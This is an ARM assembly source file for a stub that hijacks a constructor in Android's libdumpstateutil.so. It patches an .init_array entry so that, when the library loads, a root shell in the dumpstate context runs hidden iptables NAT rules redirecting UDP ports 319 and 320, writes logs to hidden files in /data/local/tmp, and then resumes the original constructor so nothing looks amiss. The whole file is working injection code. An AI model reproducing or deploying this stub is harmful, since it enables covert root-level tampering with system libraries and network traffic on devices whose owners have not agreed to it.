@ dumpstub2.S - constructor hijack for libdumpstateutil.so, self-contained
@ (no /data/local/tmp script needed): forks and execs
@   /system/bin/sh -c "<iptables redirect rules>"
@ as root in u:r:dumpstate:s0, then tail-calls the original constructor.
@
@ Placed at 0x5b64 (unused soft-float helpers, 0x19c bytes available).
@ .init_array entry at file offset 0x7cf8 -> 0x5b64.

.syntax unified
.arm
.text

.set FORK_PLT,   0x2514
.set EXECVP_PLT, 0x2544
.set EXIT_PLT,   0x2550
.set ORIG_CTOR,  0x26c5          @ original constructor (Thumb, 0x26c4 | 1)
.set STUB_ADDR,  0x5b64
.set fork_plt,   FORK_PLT
.set execvp_plt, EXECVP_PLT
.set exit_plt,   EXIT_PLT

.global stub
stub:
    push {r4, lr}
    bl   fork_plt
    cmp  r0, #0
    bne  parent

    @ ---- child: execvp("/system/bin/sh", {"sh", "-c", script, NULL}) ----
    sub  sp, sp, #16
    adr  r3, sh_arg
    str  r3, [sp, #0]
    adr  r3, dash_c
    str  r3, [sp, #4]
    adr  r3, sc_text
    str  r3, [sp, #8]
    mov  r3, #0
    str  r3, [sp, #12]
    adr  r0, sh_path
    mov  r1, sp
    bl   execvp_plt
    mov  r0, #127
    bl   exit_plt

parent:
    pop  {r4, lr}
    adr  r3, stub
    ldr  r2, lit_orig
    add  r3, r3, r2
    bx   r3                  @ tail-call original constructor (Thumb)

.align 2
lit_orig: .word ORIG_CTOR - STUB_ADDR
sh_path:  .asciz "/system/bin/sh"
sh_arg:   .asciz "sh"
dash_c:   .asciz "-c"
sc_text:  .asciz "umask 0;D=/data/local/tmp;for T in iptables ip6tables;do P=\"/system/bin/$T -t nat\";for X in 319:1319 320:1320;do $P -A PREROUTING -p udp --dport ${X%:*} -j REDIRECT --to-ports ${X#*:};done;$P -S PREROUTING>>$D/.brr;done;cat /proc/sys/kernel/random/boot_id>$D/.brs"
